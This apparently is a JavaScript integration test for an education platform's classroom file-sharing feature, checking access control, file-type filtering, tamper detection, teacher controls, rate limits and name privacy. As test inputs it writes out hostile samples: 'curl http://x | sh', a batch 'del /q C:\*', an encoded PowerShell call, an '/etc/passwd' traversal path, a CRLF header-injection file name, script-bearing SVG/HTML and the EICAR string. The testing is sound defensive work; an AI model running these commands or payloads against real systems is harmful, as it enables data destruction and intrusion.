// CS-04 (docs/CLASS-SHARE.md): Class Share against hostile clients and
// files, on the node path (CS-02/03 move files through the node; there is no
// device-to-device transport yet, so the peer-protocol tests wait for it).
// Real PostgreSQL, a SigV4-checking S3 stand-in and a ClamAV stand-in.
//  - a stock LocalSend client gets nothing from the node;
//  - accounts and devices outside the session are refused;
//  - programs, scripts, archives, macros and disguised files are refused;
//  - a stored file that changed, shrank or vanished is never sent;
//  - the teacher's pause, remove and stop take effect at once;
//  - no names on anything outside the class can see.
import { describe, it, before, after } from "node:test";
import assert from "node:assert/strict";
import crypto from "node:crypto";
import http from "node:http";
import net from "node:net";
import pg from "pg";
import { PG_URL, ID, USERS, startIdp, baseEnv, run, createDatabase, seed, startServer, login, client } from "./harness.js";
import { signS3, createS3Storage } from "../../src/s3-storage.js";

const skip = PG_URL ? false : "set EDUOS_TEST_PG_URL to a PostgreSQL 15+ superuser URL to run";
const S3 = { region: "us-east-1", bucket: "eduos-media", accessKeyId: "AKTESTCLASSSHARE", secretAccessKey: crypto.randomBytes(20).toString("hex") };
const UPLOADS_PER_MINUTE = 150;
const C1 = "c6000000-0000-4000-8000-000000000001", PU2 = "a6000000-0000-4000-8000-000000000001", PU3 = "a6000000-0000-4000-8000-000000000002";
const PDF = Buffer.from("%PDF-1.4\n1 0 obj << /Type /Catalog >> endobj\ntrailer << /Root 1 0 R >>\n%%EOF\n");
const PNG = Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), crypto.randomBytes(64)]);
const sha = b => crypto.createHash("sha256").update(b).digest("hex");
const fp = () => crypto.randomBytes(32).toString("hex");

describe("CS-04 Class Share against hostile clients and files", { skip }, () => {
  const pins = {};
  let db, idp, server, admin, s = {}, s3, clam, clamUp = true, session, env;
  const objects = new Map();
  const as = name => client(server.base, s[name]);
  const ok = (r, code = 200) => { assert.equal(r.status, code, JSON.stringify(r.body)); return r.body.data; };
  const upload = async (who, body, fileName, extra = "", kind = "shares") => {
    const csrf = (await as(who)("GET", "/api/csrf")).body.csrfToken;
    const r = await fetch(`${server.base}/api/class-share/sessions/${session}/${kind}?fileName=${encodeURIComponent(fileName)}${extra}`, {
      method: "POST", body, headers: { cookie: s[who].cookie, "content-type": "application/octet-stream", "x-csrf-token": csrf } });
    const text = await r.text();
    let json = {}; try { json = JSON.parse(text); } catch { json = { text }; }
    return { status: r.status, body: json };
  };
  const download = url => fetch(`${server.base}${url}`).then(async r => ({ status: r.status, headers: r.headers, body: Buffer.from(await r.arrayBuffer()) }));

  before(async () => {
    s3 = http.createServer((req, res) => {
      const u = new URL(req.url, "http://x"), chunks = [];
      req.on("data", c => chunks.push(c));
      req.on("end", () => {
        const path = decodeURIComponent(u.pathname), d = req.headers["x-amz-date"];
        const signed = /SignedHeaders=([^,]+)/.exec(req.headers.authorization || "")?.[1]?.split(";") || [];
        const headers = Object.fromEntries(signed.filter(h => !["host", "x-amz-date", "x-amz-content-sha256"].includes(h)).map(h => [h, req.headers[h]]));
        const date = d && new Date(`${d.slice(0, 4)}-${d.slice(4, 6)}-${d.slice(6, 8)}T${d.slice(9, 11)}:${d.slice(11, 13)}:${d.slice(13, 15)}Z`);
        const valid = Boolean(d) && signS3({ method: req.method, host: req.headers.host, path, headers, ...S3, date, payloadHash: req.headers["x-amz-content-sha256"] }).signature
          === /Signature=([0-9a-f]+)/.exec(req.headers.authorization || "")?.[1];
        if (!valid) { res.writeHead(403); return res.end("SignatureDoesNotMatch"); }
        if (req.method === "PUT") { objects.set(path, { body: Buffer.concat(chunks), type: req.headers["content-type"] }); res.writeHead(200); return res.end(); }
        if (req.method === "DELETE") { objects.delete(path); res.writeHead(204); return res.end(); }
        const o = objects.get(path);
        if (!o) { res.writeHead(404); return res.end(); }
        res.writeHead(200, { "content-type": o.type, "content-length": o.body.length }); res.end(req.method === "HEAD" ? undefined : o.body);
      });
    });
    await new Promise(r => s3.listen(0, "127.0.0.1", r));
    clam = net.createServer(sock => { let buf = Buffer.alloc(0);
      sock.on("data", d => { buf = Buffer.concat([buf, d]); if (buf.length >= 14 && buf.subarray(-4).equals(Buffer.alloc(4)))
        sock.end(!clamUp ? "INSTREAM size limit exceeded. ERROR\0" : buf.includes("EICAR-STANDARD-ANTIVIRUS-TEST-FILE") ? "stream: Eicar-Signature FOUND\0" : "stream: OK\0"); }); });
    await new Promise(r => clam.listen(0, "127.0.0.1", r));
    db = await createDatabase(); idp = await startIdp();
    env = baseEnv({ OIDC_ISSUER: idp.issuer, EDUOS_APP_ROLE: db.names.app,
      MEDIA_S3_ENDPOINT: `http://127.0.0.1:${s3.address().port}`, MEDIA_S3_REGION: S3.region, MEDIA_S3_BUCKET: S3.bucket, MEDIA_S3_PATH_STYLE: "true",
      MEDIA_S3_ACCESS_KEY_ID: S3.accessKeyId, MEDIA_S3_SECRET_ACCESS_KEY: S3.secretAccessKey, CLAMAV_HOST: "127.0.0.1", CLAMAV_PORT: String(clam.address().port), CLASS_SHARE_UPLOADS_PER_MINUTE: String(UPLOADS_PER_MINUTE) });
    const m = await run(["src/migrate.js"], { ...env, DATABASE_URL: db.ownerUrl }); assert.equal(m.code, 0, m.out);
    await seed(db.adminUrl, idp.issuer);
    admin = new pg.Client(db.adminUrl); await admin.connect();
    const q = (sql, p) => admin.query(sql, p);
    await q("SELECT set_config('app.district_id',$1,false)", [ID.d1]);
    await q("INSERT INTO users(id,oidc_issuer,oidc_subject,display_name,email) VALUES ($1,$2,'pu2','Pupil Bob','pupil.b@d1.test')", [PU2, idp.issuer]);
    await q("INSERT INTO memberships(user_id,district_id,school_id,role,is_default) VALUES ($1,$2,$3,'pupil',true)", [PU2, ID.d1, ID.s1]);
    await q("INSERT INTO student_user_links(district_id,student_id,user_id,relationship,status) VALUES ($1,$2,$3,'pupil','active')", [ID.d1, ID.bob, PU2]);
    await q("INSERT INTO courses(id, district_id, school_id, teacher_user_id, title, subject, grade_level) VALUES ($1,$2,$3,$4,'Math 3','Math','3')", [C1, ID.d1, ID.s1, USERS.t1[0]]);
    await q("INSERT INTO course_enrollments(course_id, district_id, student_id) VALUES ($1,$2,$3), ($1,$2,$4)", [C1, ID.d1, ID.alice, ID.bob]);
    await q("INSERT INTO users(id,oidc_issuer,oidc_subject,display_name,email) VALUES ($1,$2,'pu3','Pupil Carol','pupil.c@d1.test')", [PU3, idp.issuer]);
    await q("INSERT INTO memberships(user_id,district_id,school_id,role,is_default) VALUES ($1,$2,$3,'pupil',true)", [PU3, ID.d1, ID.s1]);
    await q("INSERT INTO student_user_links(district_id,student_id,user_id,relationship,status) VALUES ($1,$2,$3,'pupil','active')", [ID.d1, ID.carol, PU3]);
    server = await startServer({ ...env, DATABASE_URL: db.appUrl });
    for (const n of ["supt1", "t1", "pa", "pu"]) s[n] = await login(server.base, idp, n, { email_verified: true });
    s.pu2 = await login(server.base, idp, "pu2", { email: "pupil.b@d1.test", email_verified: true });
    s.pu3 = await login(server.base, idp, "pu3", { email: "pupil.c@d1.test", email_verified: true });
    s.supt2 = await login(server.base, idp, "supt2", { email_verified: true });
    ok(await as("supt1")("PUT", "/api/class-share/settings", { enabled: true, peerSharingAllowed: true, maxFileMb: 1, maxSessionMb: 20 }));
    session = ok(await as("t1")("POST", "/api/class-share/sessions", { courseId: C1, peerSharing: true }), 201).id;
    for (const who of ["t1", "pu", "pu2"]) ok(await as(who)("POST", `/api/class-share/sessions/${session}/join`, { fingerprint: pins[who] = fp() }));
  });
  after(async () => { await server?.stop(); await admin?.end(); await idp?.close(); await db?.drop?.(); s3?.close(); clam?.close(); });

  const to = id => `&recipientUserId=${id}`;
  const link = who => async t => (await as(who)("POST", `/api/class-share/transfers/${t}/link`));
  const count = async () => Number((await admin.query("SELECT count(*) FROM class_share_transfers")).rows[0].count);
  const keyOf = async id => (await admin.query("SELECT object_key FROM class_share_transfers WHERE id=$1", [id])).rows[0].object_key;
  const NAMES = ["Pupil A", "Pupil Bob", "Teacher S1", "Pupil Carol", "Alice", "Bob"];
  const noNames = (text, where) => { for (const n of NAMES) assert.ok(!text.includes(n), `${where} shows "${n}"`); };
  let handout;

  it("a stock LocalSend client gets nothing from the node", async () => {
    handout = ok(await upload("t1", PDF, "worksheet.pdf", "", "handouts"), 201);
    const announce = { alias: "Pupil A's phone", version: "2.0", deviceModel: "Pixel", deviceType: "mobile", fingerprint: pins.pu, port: 53317, protocol: "https", download: true };
    const probes = [["GET", "/api/localsend/v2/info"], ["POST", "/api/localsend/v2/register", announce], ["GET", "/api/localsend/v1/info"],
      ["POST", "/api/localsend/v2/prepare-upload", { info: announce, files: { f1: { id: "f1", fileName: "x.pdf", size: 10, fileType: "application/pdf", sha256: "0".repeat(64) } } }],
      ["POST", "/api/localsend/v2/upload?sessionId=s&fileId=f1&token=t"], ["POST", "/api/localsend/v2/prepare-download?sessionId=s"],
      ["GET", "/api/localsend/v2/download?sessionId=s&fileId=f1"], ["POST", "/api/localsend/v1/send-request", { info: announce, files: {} }], ["POST", "/api/localsend/v2/cancel?sessionId=s"]];
    for (const [method, path, json] of probes) {
      const r = await fetch(`${server.base}${path}`, { method, headers: { "content-type": "application/json" }, body: json ? JSON.stringify(json) : undefined });
      const text = await r.text();
      assert.ok([401, 403, 404].includes(r.status), `${method} ${path} answered ${r.status}`);
      noNames(text, `${method} ${path}`);
      assert.ok(!text.includes(handout.id) && !text.includes(session), `${method} ${path} leaks ids`);
    }
    // Even a LocalSend-style upload straight at the node's own routes needs a signed-in member and CSRF.
    const raw = await fetch(`${server.base}/api/class-share/sessions/${session}/shares?fileName=x.pdf${to(PU2)}`, { method: "POST", body: PDF, headers: { "content-type": "application/octet-stream" } });
    assert.ok([401, 403].includes(raw.status), `unauthenticated upload answered ${raw.status}`);
    const noCsrf = await fetch(`${server.base}/api/class-share/sessions/${session}/shares?fileName=x.pdf${to(PU2)}`, { method: "POST", body: PDF, headers: { cookie: s.pu.cookie, "content-type": "application/octet-stream" } });
    assert.equal(noCsrf.status, 403, "no CSRF token, no upload");
  });

  it("accounts and devices outside the session are refused", async () => {
    // A learner at the school who isn't in this class.
    assert.deepEqual(ok(await as("pu3")("GET", "/api/class-share/my-sessions")), [], "not listed");
    for (const [m, p, b] of [["POST", `/api/class-share/sessions/${session}/join`, { fingerprint: fp() }], ["GET", `/api/class-share/sessions/${session}`],
      ["GET", `/api/class-share/sessions/${session}/transfers`], ["POST", `/api/class-share/transfers/${handout.id}/link`]])
      assert.equal((await as("pu3")(m, p, b)).status, 404, `outsider ${m} ${p}`);
    assert.equal((await upload("pu3", PDF, "x.pdf", to(PU2))).status, 404, "outsider upload");
    // A parent, and another district's superintendent.
    assert.equal((await as("pa")("POST", `/api/class-share/sessions/${session}/join`, { fingerprint: fp() })).status, 404);
    assert.equal((await as("pa")("GET", "/api/class-share/my-sessions")).status, 403);
    for (const p of [`/api/class-share/sessions/${session}`, `/api/class-share/sessions/${session}/transfers`])
      assert.equal((await as("supt2")("GET", p)).status, 404, `other district ${p}`);
    assert.equal((await link("supt2")(handout.id)).status, 404);
    // One device, one learner: a second account can't reuse a pinned device.
    assert.equal((await as("pu2")("POST", `/api/class-share/sessions/${session}/join`, { fingerprint: pins.pu })).body.error, "device_already_in_session");
    for (const bad of ["", "nothex".repeat(8), "A".repeat(64), "0".repeat(63), ["0".repeat(64)], { x: 1 }])
      assert.equal((await as("pu")("POST", `/api/class-share/sessions/${session}/join`, { fingerprint: bad })).body.error, "fingerprint_sha256_hex_required", JSON.stringify(bad));
    // The pupil's sending names a classmate in this session, nobody else.
    for (const id of [PU3, USERS.pa[0], USERS.supt2[0], "not-a-uuid"])
      assert.equal((await upload("pu", PDF, "x.pdf", to(id))).body.error, "recipient_not_in_session", id);
    // Links are for the account that asked, one file, once, for a minute.
    const l = ok(await link("pu")(handout.id));
    assert.equal((await download(l.url)).status, 200);
    assert.equal((await download(l.url)).status, 404, "replayed");
    for (const forged of ["/api/class-share/files/" + "A".repeat(43), "/api/class-share/files/" + l.url.split("/").pop().slice(0, 42) + "B", "/api/class-share/files/..%2F..%2Fetc%2Fpasswd"])
      assert.equal((await download(forged)).status, 404, forged);
  });

  it("programs, scripts, archives, macros and disguised files are refused at the node, and nothing is kept", async () => {
    const PE = Buffer.concat([Buffer.from("MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff\x00\x00", "latin1"), crypto.randomBytes(48)]);
    const ELF = Buffer.concat([Buffer.from("\x7fELF\x02\x01\x01\x00", "latin1"), crypto.randomBytes(48)]);
    const MACHO = Buffer.concat([Buffer.from([0xcf, 0xfa, 0xed, 0xfe, 0x07, 0x00, 0x00, 0x01]), crypto.randomBytes(48)]);
    const zip = (...names) => Buffer.concat([Buffer.from("PK\x03\x04", "latin1"), ...names.map(n => Buffer.from(`\x00\x00${n}\x00\x00`, "latin1")), crypto.randomBytes(16)]);
    const cases = [
      [PE, "setup.exe"], [PE, "notes.pdf"], [PE, "photo.png"], [PE, "notes.pdf.exe"], [PE, "notes.exe.pdf"], [PE, "\u202Efdp.exe"],
      [ELF, "notes.txt"], [MACHO, "notes.txt"], [Buffer.from("#!/bin/sh\ncurl http://x | sh\n"), "notes.txt"], [Buffer.from("#!/usr/bin/env python3\nimport os\n"), "notes.md"],
      [Buffer.from("@echo off\r\ndel /q C:\\*\r\n"), "run.bat"], [Buffer.from("powershell -enc AAAA"), "x.ps1"],
      [zip("META-INF/MANIFEST.MF", "Main.class"), "lesson.docx"], [zip("classes.dex", "AndroidManifest.xml"), "lesson.pptx"], [zip("photo.jpg"), "photos.zip"],
      [zip("[Content_Types].xml", "word/document.xml", "word/vbaProject.bin"), "essay.docx"], [zip("[Content_Types].xml"), "essay.docm"], [zip("[Content_Types].xml"), "sheet.xlsm"],
      [Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>'), "chart.png"], [Buffer.from("<html><script>alert(1)</script></html>"), "page.pdf"],
      [Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"/>'), "chart.svg"], [Buffer.from("<html></html>"), "page.html"],
      [PDF, "notes.docx"], [PNG, "notes.pdf"], [Buffer.from("hello\x00\x01world"), "notes.txt"], [Buffer.from([0xc3, 0x28, 0xa0, 0xa1]), "notes.csv"],
      [PDF, ""], [PDF, "."], [PDF, "a".repeat(200) + ".pdf"],
    ];
    const before = await count(), stored = objects.size;
    for (const [body, name] of cases) {
      const r = await upload("pu", body, name, to(PU2));
      assert.equal(r.body.error, "file_type_not_allowed", `${JSON.stringify(name)} answered ${r.status} ${r.body.error}`);
    }
    // A virus inside a file that is otherwise a fine PDF.
    const eicarPdf = Buffer.concat([PDF, Buffer.from("X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*")]);
    assert.equal((await upload("pu", eicarPdf, "homework.pdf", to(PU2))).body.error, "file_failed_virus_scan");
    assert.equal((await upload("pu", Buffer.alloc(0), "empty.pdf", to(PU2))).status >= 400, true, "empty");
    assert.equal(await count(), before, "no refused file is logged as a transfer");
    assert.equal(objects.size, stored, "no refused file is stored");
    const blocked = (await admin.query("SELECT count(*)::int AS n FROM audit_events WHERE action='blocked' AND resource_type='class_share_transfer'")).rows[0].n;
    assert.ok(blocked >= 1, "the virus is audited");
    // Names are cleaned: no paths, no direction tricks; the download header can't be split.
    const named = ok(await upload("pu", PDF, "../../etc/a\"b\r\nX-Evil: 1.pdf", to(PU2)), 201);
    assert.equal(named.fileName, "a\"bX-Evil: 1.pdf");
    ok(await as("pu2")("POST", `/api/class-share/transfers/${named.id}/decision`, { accept: true }));
    const got = await download(ok(await link("pu2")(named.id)).url);
    assert.equal(got.status, 200);
    assert.equal(got.headers.get("x-evil"), null, "no injected header");
    assert.match(got.headers.get("content-disposition"), /^attachment; filename="a_bX-Evil_ 1\.pdf"; filename\*=UTF-8''/);
    // Text that looks like a web page is still only text: sent as a download, never rendered.
    const page = ok(await upload("pu", Buffer.from("<html><body onload=alert(1)>hi</body></html>\n"), "notes.txt", to(PU2)), 201);
    ok(await as("pu2")("POST", `/api/class-share/transfers/${page.id}/decision`, { accept: true }));
    const p = await download(ok(await link("pu2")(page.id)).url);
    assert.deepEqual([p.headers.get("content-type"), p.headers.get("x-content-type-options"), p.headers.get("content-security-policy")],
      ["text/plain; charset=utf-8", "nosniff", "sandbox; default-src 'none'"]);
    assert.match(p.headers.get("content-disposition"), /^attachment;/);
  });

  it("a stored file that changed, shrank, was swapped or vanished is never sent", async () => {
    const make = async name => { const t = ok(await upload("pu", Buffer.from(`${name} ${crypto.randomBytes(8).toString("hex")}\n`), `${name}.txt`, to(PU2)), 201);
      ok(await as("pu2")("POST", `/api/class-share/transfers/${t.id}/decision`, { accept: true })); return t; };
    const [flipped, truncated, swapped, other, gone] = [await make("flip"), await make("trunc"), await make("swap"), await make("other"), await make("gone")];
    const obj = async t => objects.get(`/${S3.bucket}/${await keyOf(t.id)}`);
    const f = await obj(flipped); f.body = Buffer.from(f.body); f.body[0] ^= 0x01;
    const tr = await obj(truncated); tr.body = tr.body.subarray(0, tr.body.length - 2);
    const sw = await obj(swapped), ot = await obj(other); sw.body = Buffer.from(ot.body.toString().replace("other", "swap!").slice(0, sw.body.length).padEnd(sw.body.length, "\n"));
    objects.delete(`/${S3.bucket}/${await keyOf(gone.id)}`);
    for (const [t, why] of [[flipped, "one byte changed"], [truncated, "shorter"], [swapped, "another file's bytes"], [gone, "missing"]]) {
      const r = await download(ok(await link("pu2")(t.id)).url);
      assert.ok([502, 410].includes(r.status), `${why}: answered ${r.status}`);
      assert.notEqual(r.headers.get("content-disposition")?.startsWith("attachment"), true, `${why}: nothing sent as a file`);
    }
    assert.equal((await download(ok(await link("pu2")(other.id)).url)).status, 200, "an untouched file still comes through");
  });

  it("the teacher's pause, remove and stop take effect at once", async () => {
    const waiting = ok(await upload("pu", PNG, "drawing.png", to(PU2)), 201);
    const accepted = ok(await upload("pu", Buffer.from("see you at lunch\n"), "lunch.txt", to(PU2)), 201);
    ok(await as("pu2")("POST", `/api/class-share/transfers/${accepted.id}/decision`, { accept: true }));
    const unused = ok(await link("pu2")(accepted.id));
    // Pause: the learner's next send is refused; what they already sent stays with the teacher's controls.
    ok(await as("t1")("POST", `/api/class-share/sessions/${session}/members/${USERS.pu[0]}/pause`));
    assert.equal((await upload("pu", PDF, "more.pdf", to(PU2))).body.error, "your_sending_is_paused");
    // Remove: a link already issued stops working, and the stored copy goes.
    const key = await keyOf(accepted.id);
    ok(await as("t1")("POST", `/api/class-share/transfers/${accepted.id}/decision`, { remove: true }));
    assert.equal((await download(unused.url)).status, 404, "an issued link dies with the file");
    assert.ok(!objects.has(`/${S3.bucket}/${key}`));
    // Stop: nothing more goes in, nobody joins, waiting files go.
    const wkey = await keyOf(waiting.id);
    ok(await as("t1")("POST", `/api/class-share/sessions/${session}/end`));
    assert.equal((await upload("t1", PDF, "late.pdf", "", "handouts")).body.error, "session_ended");
    assert.equal((await upload("pu2", PDF, "late.pdf", to(USERS.pu[0]))).body.error, "session_ended");
    assert.equal((await as("pu3")("POST", `/api/class-share/sessions/${session}/join`, { fingerprint: fp() })).status, 404);
    assert.equal((await admin.query("SELECT status FROM class_share_transfers WHERE id=$1", [waiting.id])).rows[0].status, "removed");
    assert.equal((await link("pu2")(waiting.id)).status, 409, "a removed file has no link");
    Object.assign(process.env, { ...env, DATABASE_URL: db.appUrl, PUBLIC_ORIGIN: server.base });
    const { runClassShareRetention } = await import("../../src/class-share-routes.js");
    const storage = createS3Storage({ endpoint: env.MEDIA_S3_ENDPOINT, region: S3.region, bucket: S3.bucket, accessKeyId: S3.accessKeyId, secretAccessKey: S3.secretAccessKey,
      pathStyle: true, allowHttpLoopback: true });
    const appDb = new pg.Client(db.appUrl); await appDb.connect();
    try { await runClassShareRetention({ db: appDb, storage }); } finally { await appDb.end(); }
    assert.ok(!objects.has(`/${S3.bucket}/${wkey}`), "waiting files are deleted at the next sweep after a stop");
  });

  it("a flood of uploads from one account is cut off", async () => {
    let status = 0, n = 0;
    while (status !== 429 && n++ <= UPLOADS_PER_MINUTE + 1) status = (await upload("pu3", Buffer.from("x"), "x.txt", to(PU2))).status;
    assert.equal(status, 429, `still answering ${status} after ${n} uploads in a minute`);
    assert.ok(n <= UPLOADS_PER_MINUTE + 1);
    assert.equal((await upload("pu2", PDF, "fine.pdf", to(USERS.pu[0]))).status === 429, false, "one account's flood doesn't block the class");
  });

  it("no names on anything outside the class can see", async () => {
    session = ok(await as("t1")("POST", "/api/class-share/sessions", { courseId: C1, peerSharing: true }), 201).id;
    for (const who of ["t1", "pu", "pu2"]) ok(await as(who)("POST", `/api/class-share/sessions/${session}/join`, { fingerprint: fp() }));
    const v = ok(await as("pu")("GET", `/api/class-share/sessions/${session}`));
    const ids = (await admin.query("SELECT user_id, opaque_id, session_id FROM class_share_members WHERE user_id = ANY($1)", [[USERS.pu[0], PU2]])).rows;
    for (const m of ids) {
      assert.match(m.opaque_id, /^[0-9a-f]{32}$/);
      assert.ok(!m.user_id.replaceAll("-", "").includes(m.opaque_id) && !m.opaque_id.includes(m.user_id.replaceAll("-", "").slice(0, 8)), "not derived from the account id");
    }
    const mine = ids.filter(m => m.user_id === USERS.pu[0]).map(m => m.opaque_id);
    assert.equal(new Set(mine).size, mine.length, "a new opaque id in every session");
    assert.ok(mine.length >= 2);
    assert.ok(v.me.opaqueId && !JSON.stringify(v.me).includes("Pupil"), "my discovery identity carries no name");
    // Errors and file responses on the public route carry no names.
    const t = ok(await upload("pu", Buffer.from("hi there\n"), "hi.txt", to(PU2)), 201);
    ok(await as("pu2")("POST", `/api/class-share/transfers/${t.id}/decision`, { accept: true }));
    const got = await download(ok(await link("pu2")(t.id)).url);
    noNames(JSON.stringify([...got.headers.entries()]), "download headers");
    const miss = await fetch(`${server.base}/api/class-share/files/${"Z".repeat(43)}`);
    noNames(await miss.text(), "missing link");
    // A report tells the teacher a file was reported, never who reported it or why.
    ok(await as("pu2")("POST", `/api/class-share/transfers/${t.id}/report`, { reason: "Pupil A keeps sending me this" }));
    const n = (await admin.query("SELECT title, body FROM notification_outbox WHERE ref_id=$1", [t.id])).rows[0];
    noNames(`${n.title} ${n.body}`, "the notification");
    assert.ok(!n.body.includes("keeps sending"), "the reason stays in EduOS");
  });
});
